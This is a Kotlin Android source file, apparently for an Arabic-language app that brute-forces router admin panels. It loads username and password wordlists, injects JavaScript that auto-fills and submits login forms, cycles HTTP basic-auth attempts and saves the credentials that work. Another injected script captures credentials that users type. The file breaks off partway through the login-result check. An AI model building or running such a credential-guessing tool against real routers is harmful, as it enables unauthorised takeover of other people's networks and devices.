package com.example.adminrouter

import android.annotation.SuppressLint
import android.app.AlertDialog
import android.content.ClipData
import android.content.ClipboardManager
import android.content.Context
import android.graphics.Color
import android.net.ConnectivityManager
import android.net.NetworkCapabilities
import android.net.Uri
import android.os.Bundle
import android.os.Handler
import android.os.Looper
import android.os.SystemClock
import android.view.MotionEvent
import android.view.View
import android.webkit.HttpAuthHandler
import android.webkit.WebChromeClient
import android.webkit.WebView
import android.webkit.WebViewClient
import android.webkit.WebViewDatabase
import android.widget.*
import androidx.activity.result.contract.ActivityResultContracts
import androidx.appcompat.app.AppCompatActivity
import org.json.JSONObject
import java.io.BufferedReader
import java.io.InputStreamReader
import java.text.SimpleDateFormat
import java.util.Date
import java.util.Locale

class MainActivity : AppCompatActivity() {

    private data class BrowserTab(
        var title: String,
        var url: String
    )

    private data class SavedCredential(
        val sourceType: String,
        val url: String,
        val username: String,
        val password: String,
        val timestamp: String
    )

    private lateinit var webView: WebView
    private lateinit var btnTopBack: Button
    private lateinit var etUrl: EditText
    private lateinit var btnGo: Button
    private lateinit var tvStatus: TextView
    private lateinit var btnPauseResume: Button
    private lateinit var btnTargetLogin: TextView

    private lateinit var btnZoomIn: TextView
    private lateinit var tvZoomLevel: TextView
    private lateinit var btnZoomOut: TextView

    private lateinit var btnDevices: TextView
    private lateinit var btnPages: TextView
    private lateinit var btnTranslate: TextView
    private lateinit var btnSettings: TextView

    private val tabs = mutableListOf(BrowserTab("صفحة 1", "http://192.168.0.1/"))
    private var activeTabIndex = 0

    private val browsingHistory = mutableListOf<String>()
    private val savedCredentials = mutableListOf<SavedCredential>()

    private var userList = mutableListOf("admin")
    private var passList = mutableListOf("admin", "1234", "12345678", "password", "admin123")

    private var isRunning = false
    private var isPaused = false
    private var useManualPointer = false
    private var isSingleMode = true
    private var fixedUserValue = "admin"
    private var attemptWaitMs = 1700L
    private var currentZoomPercent = 100

    private val handler = Handler(Looper.getMainLooper())
    private var combinations = mutableListOf<Pair<String, String>>()
    private var currentIndex = 0
    private var initialUrl = ""
    private var lastTestedUser = "admin"
    private var lastTestedPass = ""
    private var wasManualFormFilled = false

    private var pendingHttpAuthHandler: HttpAuthHandler? = null
    private var activeToggleBtn: Button? = null
    private var pickingUsersFile = false

    private val filePickerLauncher = registerForActivityResult(ActivityResultContracts.GetContent()) { uri: Uri? ->
        uri?.let {
            val lines = readLinesFromUri(it)
            if (lines.isNotEmpty()) {
                if (pickingUsersFile) {
                    userList = lines.toMutableList()
                    Toast.makeText(this, "تم تحميل ${userList.size} يوزر", Toast.LENGTH_SHORT).show()
                } else {
                    passList = lines.toMutableList()
                    Toast.makeText(this, "تم تحميل ${passList.size} باسورد", Toast.LENGTH_SHORT).show()
                }
            } else {
                Toast.makeText(this, "الملف فارغ", Toast.LENGTH_SHORT).show()
            }
        }
    }

    @SuppressLint("SetJavaScriptEnabled", "ClickableViewAccessibility")
    override fun onCreate(savedInstanceState: Bundle?) {
        super.onCreate(savedInstanceState)
        setContentView(R.layout.activity_main)

        initViews()
        setupWebView()
        setupDraggableTarget()
        setupListeners()
        updatePagesButtonCount()
        updatePauseResumeButton()
    }

    private fun initViews() {
        webView = findViewById(R.id.webView)
        btnTopBack = findViewById(R.id.btnTopBack)
        etUrl = findViewById(R.id.etUrl)
        btnGo = findViewById(R.id.btnGo)
        tvStatus = findViewById(R.id.tvStatus)
        btnPauseResume = findViewById(R.id.btnPauseResume)
        btnTargetLogin = findViewById(R.id.btnTargetLogin)

        btnZoomIn = findViewById(R.id.btnZoomIn)
        tvZoomLevel = findViewById(R.id.tvZoomLevel)
        btnZoomOut = findViewById(R.id.btnZoomOut)

        btnDevices = findViewById(R.id.btnDevices)
        btnPages = findViewById(R.id.btnPages)
        btnTranslate = findViewById(R.id.btnTranslate)
        btnSettings = findViewById(R.id.btnSettings)
    }

    private fun updatePagesButtonCount() {
        btnPages.text = "الصفحات (${tabs.size})"
    }

    private fun updatePauseResumeButton() {
        if (!isRunning) {
            btnPauseResume.visibility = View.GONE
            return
        }
        btnPauseResume.visibility = View.VISIBLE
        if (isPaused) {
            btnPauseResume.text = "استئناف"
            btnPauseResume.setBackgroundColor(Color.parseColor("#2E7D32"))
        } else {
            btnPauseResume.text = "إيقاف مؤقت"
            btnPauseResume.setBackgroundColor(Color.parseColor("#EF6C00"))
        }
    }

    private fun applyZoomLevel(newPercent: Int) {
        currentZoomPercent = newPercent.coerceIn(50, 200)
        webView.settings.textZoom = currentZoomPercent
        tvZoomLevel.text = "$currentZoomPercent%"
    }

    private fun recordHistory(url: String) {
        if (url.isBlank() || url == "about:blank") return
        browsingHistory.remove(url)
        browsingHistory.add(0, url)
        if (browsingHistory.size > 60) {
            browsingHistory.removeAt(browsingHistory.lastIndex)
        }
        if (activeTabIndex in tabs.indices) {
            tabs[activeTabIndex].url = url
        }
    }

    private fun attachManualCredentialCapture() {
        val captureJs = "(function(){" +
            "if(window.__adminRouterHooked)return;" +
            "window.__adminRouterHooked=true;" +
            "function getCurrentUserAndPass(){" +
            "var passEl=document.querySelector('input[type=\"password\"]');" +
            "var passVal=passEl?passEl.value:'';" +
            "var userEl=document.querySelector('input[type=\"text\"],input[type=\"email\"],input:not([type])');" +
            "var userVal=userEl?userEl.value:'admin';" +
            "return {u:userVal,p:passVal};}" +
            "document.addEventListener('submit',function(e){" +
            "var d=getCurrentUserAndPass();" +
            "if(d.p&&window.AndroidBridge){window.AndroidBridge.onManualCred(d.u||'admin',d.p);}},true);" +
            "document.addEventListener('click',function(e){" +
            "var t=e.target;" +
            "if(!t)return;" +
            "var txt=((t.innerText||t.value||t.id||'')+'').toLowerCase();" +
            "if(t.type==='submit'||txt.includes('login')||txt.includes('sign')||txt.includes('دخول')||txt.includes('تسجيل')){" +
            "var d=getCurrentUserAndPass();" +
            "if(d.p&&window.AndroidBridge){window.AndroidBridge.onManualCred(d.u||'admin',d.p);}}},true);" +
            "})();"
        webView.evaluateJavascript(captureJs, null)
    }

    @android.webkit.JavascriptInterface
    fun onManualCred(user: String, pass: String) {
        if (isRunning || pass.isBlank()) return
        runOnUiThread {
            lastTestedUser = if (user.isBlank()) "admin" else user
            lastTestedPass = pass
            wasManualFormFilled = true
        }
    }

    @SuppressLint("SetJavaScriptEnabled")
    private fun setupWebView() {
        webView.addJavascriptInterface(this, "AndroidBridge")
        webView.settings.apply {
            javaScriptEnabled = true
            domStorageEnabled = true
            builtInZoomControls = true
            displayZoomControls = false
            setSupportZoom(true)
            useWideViewPort = true
            loadWithOverviewMode = true
            textZoom = currentZoomPercent
        }
        webView.webChromeClient = object : WebChromeClient() {
            override fun onReceivedTitle(view: WebView?, title: String?) {
                super.onReceivedTitle(view, title)
                if (!title.isNullOrBlank() && activeTabIndex in tabs.indices) {
                    tabs[activeTabIndex].title = title.trim()
                }
            }
        }
        webView.webViewClient = object : WebViewClient() {
            override fun onPageFinished(view: WebView?, url: String?) {
                super.onPageFinished(view, url)
                webView.settings.textZoom = currentZoomPercent
                url?.let {
                    etUrl.setText(it)
                    recordHistory(it)
                }
                attachManualCredentialCapture()
                if (!isRunning && wasManualFormFilled && lastTestedPass.isNotBlank()) {
                    val cur = url ?: ""
                    val looksLogin = cur.contains("login", ignoreCase = true) || cur.contains("auth", ignoreCase = true)
                    if (!looksLogin && cur.isNotEmpty()) {
                        wasManualFormFilled = false
                        saveCredential("يدوي", cur, lastTestedUser, lastTestedPass)
                        tvStatus.text = "تم حفظ الرمز يدوياً: $lastTestedUser / $lastTestedPass"
                    }
                }
            }

            override fun onReceivedHttpAuthRequest(
                view: WebView?,
                authHandler: HttpAuthHandler?,
                host: String?,
                realm: String?
            ) {
                pendingHttpAuthHandler = authHandler
                if (isRunning && !isPaused && currentIndex < combinations.size && authHandler != null) {
                    val (u, p) = combinations[currentIndex]
                    val finalUser = if (u.isEmpty()) "admin" else u
                    authHandler.proceed(finalUser, p)
                    pendingHttpAuthHandler = null
                    handler.postDelayed({
                        if (isRunning && !isPaused) verifyLoginResult(finalUser, p)
                    }, attemptWaitMs)
                } else {
                    authHandler?.cancel()
                }
            }
        }
        webView.loadUrl(etUrl.text.toString())
    }

    @SuppressLint("ClickableViewAccessibility")
    private fun setupDraggableTarget() {
        var dX = 0f
        var dY = 0f
        btnTargetLogin.setOnTouchListener { view, event ->
            val parent = view.parent as View
            when (event.action) {
                MotionEvent.ACTION_DOWN -> {
                    dX = view.x - event.rawX
                    dY = view.y - event.rawY
                }
                MotionEvent.ACTION_MOVE -> {
                    var newX = event.rawX + dX
                    var newY = event.rawY + dY
                    newX = newX.coerceIn(0f, (parent.width - view.width).toFloat().coerceAtLeast(0f))
                    newY = newY.coerceIn(0f, (parent.height - view.height).toFloat().coerceAtLeast(0f))
                    view.x = newX
                    view.y = newY
                }
            }
            true
        }
    }

    private fun setupListeners() {
        btnTopBack.setOnClickListener {
            if (webView.canGoBack()) {
                webView.goBack()
            } else {
                Toast.makeText(this, "لا توجد صفحة سابقة", Toast.LENGTH_SHORT).show()
            }
        }

        btnGo.setOnClickListener {
            var url = etUrl.text.toString().trim()
            if (!url.startsWith("http://") && !url.startsWith("https://")) {
                url = "http://$url"
            }
            etUrl.setText(url)
            webView.loadUrl(url)
        }

        btnPauseResume.setOnClickListener {
            if (!isRunning) return@setOnClickListener
            if (isPaused) {
                isPaused = false
                updatePauseResumeButton()
                tvStatus.text = "استئناف الاختبار من المحاولة (${currentIndex + 1}/${combinations.size})..."
                runNextAttempt()
            } else {
                isPaused = true
                handler.removeCallbacksAndMessages(null)
                updatePauseResumeButton()
                tvStatus.text = "متوقف مؤقتاً عند (${currentIndex + 1}/${combinations.size}) — اضغط استئناف"
            }
        }

        btnZoomIn.setOnClickListener {
            applyZoomLevel(currentZoomPercent + 15)
        }

        btnZoomOut.setOnClickListener {
            applyZoomLevel(currentZoomPercent - 15)
        }

        btnDevices.setOnClickListener {
            val commonRouters = arrayOf(
                "http://192.168.0.1/",
                "http://192.168.1.1/",
                "http://192.168.1.5/",
                "http://192.168.8.1/",
                "http://192.168.10.10/",
                "http://192.168.100.1/"
            )
            AlertDialog.Builder(this)
                .setTitle("عناوين الراوترات الشائعة")
                .setItems(commonRouters) { _, which ->
                    etUrl.setText(commonRouters[which])
                    webView.loadUrl(commonRouters[which])
                }
                .show()
        }

        btnPages.setOnClickListener {
            showPagesMenuDialog()
        }

        btnTranslate.setOnClickListener {
            showTranslationOptionsDialog()
        }

        btnSettings.setOnClickListener {
            showMainPropertiesMenu()
        }
    }

    private fun showPagesMenuDialog() {
        val currentTabLabel = "التبويب النشط: ${activeTabIndex + 1} من ${tabs.size}"
        val options = arrayOf(
            "➕ إضافة صفحة جديدة",
            "📑 عرض الصفحات المفتوحة (${tabs.size})",
            "⬅️ رجوع للخلف",
            "➡️ تقدم للأمام",
            "🔄 تحديث الصفحة"
        )

        AlertDialog.Builder(this)
            .setTitle("الصفحات ($currentTabLabel)")
            .setItems(options) { _, which ->
                when (which) {
                    0 -> addNewTab()
                    1 -> showOpenTabsDialog()
                    2 -> if (webView.canGoBack()) webView.goBack()
                    3 -> if (webView.canGoForward()) webView.goForward()
                    4 -> webView.reload()
                }
            }
            .show()
    }

    private fun addNewTab() {
        val input = EditText(this).apply {
            hint = "http://192.168.1.1/"
            setText("http://192.168.1.1/")
            setPadding(36, 24, 36, 24)
        }
        AlertDialog.Builder(this)
            .setTitle("إضافة صفحة جديدة")
            .setView(input)
            .setPositiveButton("فتح") { _, _ ->
                var url = input.text.toString().trim()
                if (url.isEmpty()) url = "http://192.168.0.1/"
                if (!url.startsWith("http://") && !url.startsWith("https://")) {
                    url = "http://$url"
                }
                if (activeTabIndex in tabs.indices) {
                    tabs[activeTabIndex].url = webView.url ?: etUrl.text.toString()
                }
                tabs.add(BrowserTab("صفحة ${tabs.size + 1}", url))
                activeTabIndex = tabs.lastIndex
                updatePagesButtonCount()
                etUrl.setText(url)
                webView.loadUrl(url)
            }
            .setNegativeButton("إلغاء", null)
            .show()
    }

    private fun showOpenTabsDialog() {
        val labels = tabs.mapIndexed { idx, tab ->
            val mark = if (idx == activeTabIndex) " [نشط]" else ""
            "${idx + 1}. ${tab.title}$mark\n${tab.url}"
        }.toTypedArray()

        AlertDialog.Builder(this)
            .setTitle("الصفحات المفتوحة (${tabs.size})")
            .setItems(labels) { _, which ->
                if (activeTabIndex in tabs.indices) {
                    tabs[activeTabIndex].url = webView.url ?: etUrl.text.toString()
                }
                activeTabIndex = which
                val targetUrl = tabs[which].url
                etUrl.setText(targetUrl)
                webView.loadUrl(targetUrl)
                updatePagesButtonCount()
            }
            .setNeutralButton("إغلاق التبويب الحالي") { _, _ ->
                if (tabs.size > 1) {
                    tabs.removeAt(activeTabIndex)
                    if (activeTabIndex >= tabs.size) activeTabIndex = tabs.lastIndex
                    updatePagesButtonCount()
                    val nextUrl = tabs[activeTabIndex].url
                    etUrl.setText(nextUrl)
                    webView.loadUrl(nextUrl)
                } else {
                    Toast.makeText(this, "يجب بقاء صفحة واحدة على الأقل", Toast.LENGTH_SHORT).show()
                }
            }
            .setNegativeButton("إغلاق", null)
            .show()
    }

    private fun showMainPropertiesMenu() {
        val testStatusLabel = if (isRunning) "إيقاف الاختبار الجاري" else "بدء / إعدادات الاختبار"
        val menuItems = arrayOf(
            "⚡ $testStatusLabel",
            "🌐 معرفة البوابة (Gateway Info)",
            "🕒 السجل (History - ${browsingHistory.size})",
            "🔐 قائمة حفظ الرمز (Saved - ${savedCredentials.size})"
        )

        AlertDialog.Builder(this)
            .setTitle("الخصائص")
            .setItems(menuItems) { _, which ->
                when (which) {
                    0 -> {
                        if (isRunning) {
                            stopTesting("تم إيقاف الاختبار يدوياً.")
                        } else {
                            showTestConfigDialog()
                        }
                    }
                    1 -> showGatewayInfoDialog()
                    2 -> showHistoryDialog()
                    3 -> showSavedCredentialsDialog()
                }
            }
            .show()
    }

    private fun showGatewayInfoDialog() {
        val cm = getSystemService(Context.CONNECTIVITY_SERVICE) as ConnectivityManager
        val activeNet = cm.activeNetwork
        val caps = if (activeNet != null) cm.getNetworkCapabilities(activeNet) else null
        val connType = when {
            caps == null -> "غير متصل"
            caps.hasTransport(NetworkCapabilities.TRANSPORT_WIFI) -> "Wi-Fi"
            caps.hasTransport(NetworkCapabilities.TRANSPORT_CELLULAR) -> "بيانات الهاتف"
            caps.hasTransport(NetworkCapabilities.TRANSPORT_ETHERNET) -> "Ethernet"
            else -> "أخرى"
        }

        val currentPageUrl = webView.url ?: etUrl.text.toString()
        val parsedUri = Uri.parse(currentPageUrl)
        val hostIp = parsedUri.host ?: "غير معروف"
        val scheme = parsedUri.scheme ?: "http"
        val port = if (parsedUri.port != -1) parsedUri.port.toString() else "تلقائي"

        val infoText = "نوع الاتصال الحالي: $connType\n" +
            "عنوان البوابة / المضيف: $hostIp\n" +
            "البروتوكول: $scheme | المنفذ: $port\n" +
            "الرابط الكامل: $currentPageUrl"

        AlertDialog.Builder(this)
            .setTitle("معرفة البوابة (Gateway)")
            .setMessage(infoText)
            .setPositiveButton("نسخ العنوان") { _, _ ->
                copyToClipboard("Gateway", hostIp)
            }
            .setNegativeButton("إغلاق", null)
            .show()
    }

    private fun showHistoryDialog() {
        if (browsingHistory.isEmpty()) {
            Toast.makeText(this, "السجل فارغ حالياً", Toast.LENGTH_SHORT).show()
            return
        }
        val items = browsingHistory.toTypedArray()
        AlertDialog.Builder(this)
            .setTitle("السجل (${browsingHistory.size})")
            .setItems(items) { _, which ->
                val chosen = items[which]
                etUrl.setText(chosen)
                webView.loadUrl(chosen)
            }
            .setNeutralButton("مسح السجل") { _, _ ->
                browsingHistory.clear()
                Toast.makeText(this, "تم مسح السجل", Toast.LENGTH_SHORT).show()
            }
            .setNegativeButton("إغلاق", null)
            .show()
    }

    private fun saveCredential(sourceType: String, url: String, user: String, pass: String) {
        val timeStr = SimpleDateFormat("HH:mm:ss", Locale.getDefault()).format(Date())
        val exists = savedCredentials.any {
            it.url == url && it.username == user && it.password == pass
        }
        if (!exists) {
            savedCredentials.add(0, SavedCredential(sourceType, url, user, pass, timeStr))
        }
    }

    private fun showSavedCredentialsDialog() {
        if (savedCredentials.isEmpty()) {
            AlertDialog.Builder(this)
                .setTitle("قائمة حفظ الرمز")
                .setMessage("لا توجد رموز محفوظة بعد.\nيتم الحفظ تلقائياً عند نجاح الاختبار أو عند إدخال رمز يدوياً.")
                .setPositiveButton("حسناً", null)
                .show()
            return
        }

        val displayList = savedCredentials.map { cred ->
            "[${cred.sourceType}] User: ${cred.username} | Pass: ${cred.password}\n${cred.url} (${cred.timestamp})"
        }.toTypedArray()

        AlertDialog.Builder(this)
            .setTitle("قائمة حفظ الرمز (${savedCredentials.size})")
            .setItems(displayList) { _, which ->
                val cred = savedCredentials[which]
                copyToClipboard("Password", cred.password)
            }
            .setNeutralButton("مسح القائمة") { _, _ ->
                savedCredentials.clear()
                Toast.makeText(this, "تم مسح قائمة الرمز المحفوظة", Toast.LENGTH_SHORT).show()
            }
            .setNegativeButton("إغلاق", null)
            .show()
    }

    private fun copyToClipboard(label: String, value: String) {
        val cm = getSystemService(Context.CLIPBOARD_SERVICE) as ClipboardManager
        cm.setPrimaryClip(ClipData.newPlainText(label, value))
        Toast.makeText(this, "تم النسخ: $value", Toast.LENGTH_SHORT).show()
    }

    private fun showTranslationOptionsDialog() {
        val options = arrayOf(
            "⚡ ترجمة فورية داخل الصفحة (RTL + قاموس المصطلحات)",
            "🌐 فتح الصفحة عبر ترجمة كوكل (Google Translate)"
        )
        AlertDialog.Builder(this)
            .setTitle("ترجمة للعربي")
            .setItems(options) { _, which ->
                when (which) {
                    0 -> applySmartPageTranslation()
                    1 -> openInGoogleTranslate()
                }
            }
            .show()
    }

    private fun applySmartPageTranslation() {
        val translateJs = "(function(){" +
            "var dict={" +
            "'login password':'كلمة مرور الدخول','login':'دخول','log in':'دخول','sign in':'تسجيل الدخول'," +
            "'username':'اسم المستخدم','password':'كلمة المرور','submit':'إرسال','ok':'موافق'," +
            "'status':'الحالة','wireless':'اللاسلكي','wifi':'واي فاي','internet':'الإنترنت'," +
            "'wan':'الإنترنت WAN','lan':'الشبكة المحلية LAN','dhcp':'توزيع العناوين DHCP'," +
            "'security':'الأمان','settings':'الإعدادات','advanced':'متقدم','logout':'خروج'," +
            "'reboot':'إعادة تشغيل','save':'حفظ','cancel':'إلغاء','apply':'تطبيق','refresh':'تحديث'," +
            "'connected':'متصل','disconnected':'غير متصل','admin':'المدير','administration':'الإدارة'," +
            "'mac address':'عنوان MAC','ip address':'عنوان IP','subnet mask':'قناع الشبكة','gateway':'البوابة'" +
            "};" +
            "function walkDoc(doc){if(!doc||!doc.body)return;" +
            "doc.documentElement.setAttribute('dir','rtl');" +
            "doc.body.style.direction='rtl';" +
            "var walker=doc.createTreeWalker(doc.body,NodeFilter.SHOW_TEXT,null,false);" +
            "var node;while(node=walker.nextNode()){" +
            "var raw=node.nodeValue;if(!raw)continue;" +
            "var key=raw.trim().toLowerCase();" +
            "if(dict[key]){node.nodeValue=raw.replace(raw.trim(),dict[key]);}}" +
            "var inputs=doc.querySelectorAll('input[placeholder]');" +
            "for(var i=0;i<inputs.length;i++){" +
            "var ph=inputs[i].getAttribute('placeholder')||'';" +
            "var pKey=ph.trim().toLowerCase();" +
            "if(dict[pKey]){inputs[i].setAttribute('placeholder',dict[pKey]);}}" +
            "}" +
            "walkDoc(document);" +
            "var frames=document.querySelectorAll('iframe,frame');" +
            "for(var f=0;f<frames.length;f++){try{" +
            "var fDoc=frames[f].contentDocument||frames[f].contentWindow.document;" +
            "walkDoc(fDoc);}catch(e){}}" +
            "})();"
        webView.evaluateJavascript(translateJs, null)
        Toast.makeText(this, "تم تطبيق الترجمة الفورية والاتجاه العربي", Toast.LENGTH_SHORT).show()
    }

    private fun openInGoogleTranslate() {
        val currentUrl = webView.url ?: etUrl.text.toString().trim()
        val encoded = Uri.encode(currentUrl)
        val gTranslateUrl = "https://translate.google.com/translate?sl=auto&tl=ar&u=$encoded"
        etUrl.setText(gTranslateUrl)
        webView.loadUrl(gTranslateUrl)
    }

    private fun showTestConfigDialog() {
        val dialogView = layoutInflater.inflate(R.layout.dialog_test_settings, null)
        val btnDialogBack = dialogView.findViewById<Button>(R.id.btnDialogBack)
        val rbAutoClick = dialogView.findViewById<RadioButton>(R.id.rbAutoClick)
        val rbManualPointer = dialogView.findViewById<RadioButton>(R.id.rbManualPointer)
        val rbSingleField = dialogView.findViewById<RadioButton>(R.id.rbSingleField)
        val rbDualField = dialogView.findViewById<RadioButton>(R.id.rbDualField)
        val etFixedUser = dialogView.findViewById<EditText>(R.id.etFixedUser)

        val rbSpeedSlow = dialogView.findViewById<RadioButton>(R.id.rbSpeedSlow)
        val rbSpeedNormal = dialogView.findViewById<RadioButton>(R.id.rbSpeedNormal)
        val rbSpeedFast = dialogView.findViewById<RadioButton>(R.id.rbSpeedFast)

        val btnLoadPass = dialogView.findViewById<Button>(R.id.btnLoadPass)
        val btnLoadUsers = dialogView.findViewById<Button>(R.id.btnLoadUsers)
        val btnToggleTest = dialogView.findViewById<Button>(R.id.btnToggleTest)

        rbAutoClick.isChecked = !useManualPointer
        rbManualPointer.isChecked = useManualPointer

        rbSingleField.isChecked = isSingleMode
        rbDualField.isChecked = !isSingleMode
        etFixedUser.setText(fixedUserValue)
        etFixedUser.visibility = if (isSingleMode) View.VISIBLE else View.GONE

        when (attemptWaitMs) {
            2600L -> rbSpeedSlow.isChecked = true
            1000L -> rbSpeedFast.isChecked = true
            else -> rbSpeedNormal.isChecked = true
        }

        rbManualPointer.setOnCheckedChangeListener { _, isChecked ->
            btnTargetLogin.visibility = if (isChecked) View.VISIBLE else View.GONE
        }

        rbSingleField.setOnCheckedChangeListener { _, isChecked ->
            etFixedUser.visibility = if (isChecked) View.VISIBLE else View.GONE
        }

        btnLoadPass.setOnClickListener {
            pickingUsersFile = false
            filePickerLauncher.launch("text/*")
        }

        btnLoadUsers.setOnClickListener {
            pickingUsersFile = true
            filePickerLauncher.launch("text/*")
        }

        activeToggleBtn = btnToggleTest
        updateToggleButtonAppearance()

        val dialog = AlertDialog.Builder(this)
            .setView(dialogView)
            .create()

        btnDialogBack.setOnClickListener {
            saveDialogSettings(rbManualPointer, rbSingleField, etFixedUser, rbSpeedSlow, rbSpeedFast)
            activeToggleBtn = null
            dialog.dismiss()
        }

        btnToggleTest.setOnClickListener {
            saveDialogSettings(rbManualPointer, rbSingleField, etFixedUser, rbSpeedSlow, rbSpeedFast)
            if (isRunning) {
                stopTesting("تم إيقاف الاختبار يدوياً.")
            } else {
                startTesting()
                dialog.dismiss()
            }
        }

        dialog.setOnDismissListener {
            activeToggleBtn = null
        }

        dialog.show()
    }

    private fun saveDialogSettings(
        rbManualPointer: RadioButton,
        rbSingleField: RadioButton,
        etFixedUser: EditText,
        rbSpeedSlow: RadioButton,
        rbSpeedFast: RadioButton
    ) {
        useManualPointer = rbManualPointer.isChecked
        btnTargetLogin.visibility = if (useManualPointer) View.VISIBLE else View.GONE

        isSingleMode = rbSingleField.isChecked
        fixedUserValue = etFixedUser.text.toString().trim()
        attemptWaitMs = when {
            rbSpeedSlow.isChecked -> 2600L
            rbSpeedFast.isChecked -> 1000L
            else -> 1700L
        }
    }

    private fun updateToggleButtonAppearance() {
        activeToggleBtn?.let { btn ->
            if (isRunning) {
                btn.text = "إيقاف الاختبار"
                btn.setBackgroundColor(Color.parseColor("#C62828"))
            } else {
                btn.text = "بدء الاختبار"
                btn.setBackgroundColor(Color.parseColor("#2E7D32"))
            }
        }
    }

    private fun startTesting() {
        combinations.clear()
        if (isSingleMode) {
            for (pass in passList) {
                combinations.add(Pair(fixedUserValue, pass))
            }
        } else {
            for (user in userList) {
                for (pass in passList) {
                    combinations.add(Pair(user, pass))
                }
            }
        }

        if (combinations.isEmpty()) {
            Toast.makeText(this, "القائمة فارغة!", Toast.LENGTH_SHORT).show()
            return
        }

        WebViewDatabase.getInstance(this).clearHttpAuthUsernamePassword()
        isRunning = true
        isPaused = false
        currentIndex = 0
        initialUrl = webView.url ?: ""
        updateToggleButtonAppearance()
        updatePauseResumeButton()
        runNextAttempt()
    }

    private fun stopTesting(reason: String) {
        isRunning = false
        isPaused = false
        handler.removeCallbacksAndMessages(null)
        pendingHttpAuthHandler?.cancel()
        pendingHttpAuthHandler = null
        updateToggleButtonAppearance()
        updatePauseResumeButton()
        tvStatus.text = reason
    }

    private fun runNextAttempt() {
        if (!isRunning || isPaused) return

        if (currentIndex >= combinations.size) {
            stopTesting("انتهى الفحص بالكامل دون تطابق.")
            return
        }

        val (user, pass) = combinations[currentIndex]
        lastTestedUser = if (user.isEmpty()) "admin" else user
        lastTestedPass = pass

        val attemptNum = currentIndex + 1
        tvStatus.text = "($attemptNum/${combinations.size}) User: $user | Pass: $pass"

        val safeUserJson = JSONObject.quote(user)
        val safePassJson = JSONObject.quote(pass)
        val shouldAutoSubmit = if (!useManualPointer) "true" else "false"

        val jsFillAndSubmit = "(function(){" +
            "var uVal=" + safeUserJson + ",pVal=" + safePassJson + ",shouldAutoSubmit=" + shouldAutoSubmit + ";" +
            "function setNativeValue(el,val){if(!el)return;el.focus();el.value=val;" +
            "el.dispatchEvent(new Event('input',{bubbles:true}));" +
            "el.dispatchEvent(new Event('change',{bubbles:true}));" +
            "el.dispatchEvent(new KeyboardEvent('keyup',{bubbles:true,key:'a',code:'KeyA'}));}" +
            "function triggerAutoLogin(doc,passInput){if(!shouldAutoSubmit||!doc)return;" +
            "var kw=['login','log in','signin','sign in','submit','ok','enter','دخول','تسجيل'];" +
            "var cands=doc.querySelectorAll('button,input[type=\"submit\"],input[type=\"button\"],a[role=\"button\"]');" +
            "for(var i=0;i<cands.length;i++){var el=cands[i];var st=window.getComputedStyle(el);" +
            "if(!st||st.display==='none'||st.visibility==='hidden')continue;" +
            "var txt=((el.innerText||el.value||el.title||el.id||'')+'').toLowerCase().trim();" +
            "var matched=(el.type==='submit');" +
            "if(!matched){for(var k=0;k<kw.length;k++){if(txt.includes(kw[k])){matched=true;break;}}}" +
            "if(matched){el.focus();el.dispatchEvent(new MouseEvent('mousedown',{bubbles:true}));el.click();el.dispatchEvent(new MouseEvent('mouseup',{bubbles:true}));return;}}" +
            "if(passInput){passInput.dispatchEvent(new KeyboardEvent('keydown',{bubbles:true,key:'Enter',code:'Enter',keyCode:13}));" +
            "passInput.dispatchEvent(new KeyboardEvent('keyup',{bubbles:true,key:'Enter',code:'Enter',keyCode:13}));" +
            "if(passInput.form){try{passInput.form.submit();}catch(e){}}}}" +
            "function processDoc(doc){if(!doc)return false;" +
            "var passField=doc.querySelector('input[type=\"password\"]');if(!passField)return false;" +
            "var textFields=doc.querySelectorAll('input[type=\"text\"],input[type=\"email\"],input:not([type])');" +
            "var userField=null;for(var i=0;i<textFields.length;i++){var st=window.getComputedStyle(textFields[i]);" +
            "if(st&&st.display!=='none'&&st.visibility!=='hidden'){userField=textFields[i];break;}}" +
            "if(userField&&uVal!==''){setNativeValue(userField,uVal);}" +
            "setNativeValue(passField,pVal);triggerAutoLogin(doc,passField);return true;}" +
            "if(processDoc(document))return 'filled';" +
            "var frames=document.querySelectorAll('iframe,frame');" +
            "for(var f=0;f<frames.length;f++){try{var fDoc=frames[f].contentDocument||frames[f].contentWindow.document;" +
            "if(processDoc(fDoc))return 'filled';}catch(e){}}" +
            "return 'no_form';})();"

        webView.evaluateJavascript(jsFillAndSubmit) { res ->
            if (!isRunning || isPaused) return@evaluateJavascript

            val cleanRes = res?.replace("\"", "") ?: "no_form"
            if (cleanRes == "no_form" && currentIndex > 0) {
                val prev = combinations[currentIndex - 1]
                onSuccessFound(prev.first, prev.second)
                return@evaluateJavascript
            }

            handler.postDelayed({
                if (!isRunning || isPaused) return@postDelayed
                if (useManualPointer && btnTargetLogin.visibility == View.VISIBLE) {
                    simulateTouchOnTarget()
                }
                handler.postDelayed({
                    if (!isRunning || isPaused) return@postDelayed
                    verifyLoginResult(user, pass)
                }, attemptWaitMs)
            }, 250)
        }
    }

    private fun simulateTouchOnTarget() {
        val targetCenterX = btnTargetLogin.x + (btnTargetLogin.width / 2f)
        val targetCenterY = btnTargetLogin.y + (btnTargetLogin.height / 2f)

        val downTime = SystemClock.uptimeMillis()
        val eventTime = SystemClock.uptimeMillis() + 40

        val downEvent = MotionEvent.obtain(
            downTime, eventTime, MotionEvent.ACTION_DOWN, targetCenterX, targetCenterY, 0
        )
        val upEvent = MotionEvent.obtain(
            downTime, eventTime + 40, MotionEvent.ACTION_UP, targetCenterX, targetCenterY, 0
        )

        webView.dispatchTouchEvent(downEvent)
        webView.dispatchTouchEvent(upEvent)

        downEvent.recycle()
        upEvent.recycle()
    }

    private fun verifyLoginResult(testedUser: String, testedPass: String) {
        val currentUrl = webView.url ?: ""

        val inspectJs = "(function(){" +
            "function hasVisiblePass(doc){if(!doc)return false;" +
            "var inputs=doc.querySelectorAll('input[type=\"password\"]');" +
            "for(var i=0;i<inputs.length;i++){var st=window.getComputedStyle(inputs[i]);" +
            "if(st&&st.display!=='none'&&st.visibility!=='hidden')return true;}return false;}" +
            "var passVisible=hasVisiblePass(document);" +
            "var bodyText=(document.body&&document.body.innerText)?document.body.innerText:'';" +
            "var frames=document.querySelectorAll('iframe,frame');" +
            "for(var f=0;f<frames.length;f++){try{var fDoc=frames[f].contentDocument||frames[f].contentWindow.document;" +
            "if(hasVisiblePass(fDoc))passVisible=true;" +
            "if(fDoc&&fDoc.body&&fDoc.body.innerText){bodyText+='\\n'+fDoc.body.innerText;}}catch(e){}}" +
            "var lower=bodyText.toLowerCase();" +
            "var failed=lower.includes('username or password is incorrect')||" +
            "lower.includes('troubleshooting below')||" +
            "lower.includes('incorrect password')||" +
